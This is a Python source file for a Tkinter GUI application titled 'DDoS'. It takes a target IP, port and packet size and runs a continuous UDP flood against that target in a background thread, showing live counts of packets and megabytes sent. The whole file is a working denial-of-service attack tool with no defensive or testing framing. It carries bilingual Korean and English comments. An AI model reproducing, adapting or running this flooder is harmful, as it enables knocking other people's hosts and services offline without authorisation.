import tkinter as tk
from tkinter import ttk, scrolledtext
import socket
import threading
import time
import sys

is_running = False
request_count = 0
total_data_sent = 0

def start_attack():
    global is_running
    global request_count
    global total_data_sent

    if is_running:
        return

    # 입력값 가져오기 / Get Input
    target_ip = ip_entry.get()
    try:
        target_port = int(port_entry.get())
        packet_size = int(size_entry.get())
    except ValueError:
        log_message("Error: Port and packet size must be numbers.")
        return

    if not target_ip or target_port <= 0 or packet_size <= 0:
        log_message("Error: Please enter all fields correctly.")
        return

    is_running = True
    request_count = 0
    total_data_sent = 0
    
    # GUI 업데이트 / GUI Update
    start_button.config(state=tk.DISABLED)
    stop_button.config(state=tk.NORMAL)
    log_message("UDP Flood attack started...")
    
    # 별도 스레드에서 공격 실행 / Start attack through treads
    attack_thread = threading.Thread(target=ddos_attack, args=(target_ip, target_port, packet_size))
    attack_thread.daemon = True 
    attack_thread.start()

def stop_attack():
  
    global is_running
    if not is_running:
        return

    is_running = False
    log_message("Attack stop requested. Shutting down...")

def ddos_attack(target_ip, target_port, packet_size):
    global is_running
    global request_count
    global total_data_sent

    try:
        # 패킷 데이터 생성 / Gen Packet Data
        data = b'\x00' * packet_size
        
        # UDP 소켓 생성 / Gen UDP Socket
        udp_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        udp_socket.settimeout(0.5)

        start_time = time.time()
        
        while is_running:
            try:
                # 패킷 전송 / Reqeust Packet 
                udp_socket.sendto(data, (target_ip, target_port))
                request_count += 1
                total_data_sent += packet_size
                
                # GUI 업데이트 / GUI Update
                if request_count % 1000 == 0:  # 너무 잦은 업데이트 방지
                    update_labels()
                
            except socket.error as e:
                # 오류 메시지를 로그에 기록 / Record error logs
                log_message(f"Socket error occurred: {e}")
                
        update_labels()
        log_message("Attack has been completely stopped.")
        
    except Exception as e:
        log_message(f"Error occurred: {e}")
        
    finally:
        udp_socket.close()
        start_button.config(state=tk.NORMAL)
        stop_button.config(state=tk.DISABLED)
        is_running = False

def update_labels():
    request_label.config(text=f"Total requests: {request_count}")
    data_label.config(text=f"Total data sent: {total_data_sent / 1024 / 1024:.2f} MB")
    
def log_message(message):
    log_text.insert(tk.END, message + "\n")
    log_text.see(tk.END)

def create_gui():
    global ip_entry, port_entry, size_entry
    global request_label, data_label
    global log_text
    global start_button, stop_button
    
    root = tk.Tk()
    root.title("DDoS")
    root.geometry("600x450")
    
    # 폰트 설정 / Font Configuration 
    default_font = ("Helvetica", 12)
    label_font = ("Helvetica", 12, "bold")

    # 프레임 / Frame Configuration 
    input_frame = ttk.LabelFrame(root, text="Target Information", padding=(10, 10))
    input_frame.pack(padx=20, pady=10, fill="x")

    status_frame = ttk.LabelFrame(root, text="Progress Status", padding=(10, 10))
    status_frame.pack(padx=20, pady=10, fill="x")

    log_frame = ttk.LabelFrame(root, text="Log", padding=(10, 10))
    log_frame.pack(padx=20, pady=10, fill="both", expand=True)

    # 입력 위젯 / Input Box
    ttk.Label(input_frame, text="Target IP:", font=default_font).grid(row=0, column=0, padx=5, pady=5, sticky="w")
    ip_entry = ttk.Entry(input_frame, font=default_font)
    ip_entry.grid(row=0, column=1, padx=5, pady=5, sticky="ew")
    
    ttk.Label(input_frame, text="Target Port:", font=default_font).grid(row=1, column=0, padx=5, pady=5, sticky="w")
    port_entry = ttk.Entry(input_frame, font=default_font)
    port_entry.grid(row=1, column=1, padx=5, pady=5, sticky="ew")

    ttk.Label(input_frame, text="Packet Size (Bytes)(Max = 65,507):", font=default_font).grid(row=2, column=0, padx=5, pady=5, sticky="w")
    size_entry = ttk.Entry(input_frame, font=default_font)
    size_entry.grid(row=2, column=1, padx=5, pady=5, sticky="ew")

    input_frame.grid_columnconfigure(1, weight=1)

    # 버튼 / Start Button
    start_button = ttk.Button(input_frame, text="Start Attack", command=start_attack)
    start_button.grid(row=3, column=0, padx=5, pady=10, sticky="ew")

    stop_button = ttk.Button(input_frame, text="Stop Attack", command=stop_attack, state=tk.DISABLED)
    stop_button.grid(row=3, column=1, padx=5, pady=10, sticky="ew")

    # 진행 데이터 라벨 / Data label
    request_label = ttk.Label(status_frame, text="Total requests: 0", font=label_font)
    request_label.pack(side="left", padx=10, pady=5)
    
    data_label = ttk.Label(status_frame, text="Total data sent: 0.00 MB", font=label_font)
    data_label.pack(side="right", padx=10, pady=5)
    
    # 로그 창 / Log console
    log_text = scrolledtext.ScrolledText(log_frame, wrap=tk.WORD, font=("Consolas", 10))
    log_text.pack(expand=True, fill="both")
    log_text.config(state=tk.NORMAL)

    root.mainloop()

if __name__ == "__main__":
    create_gui()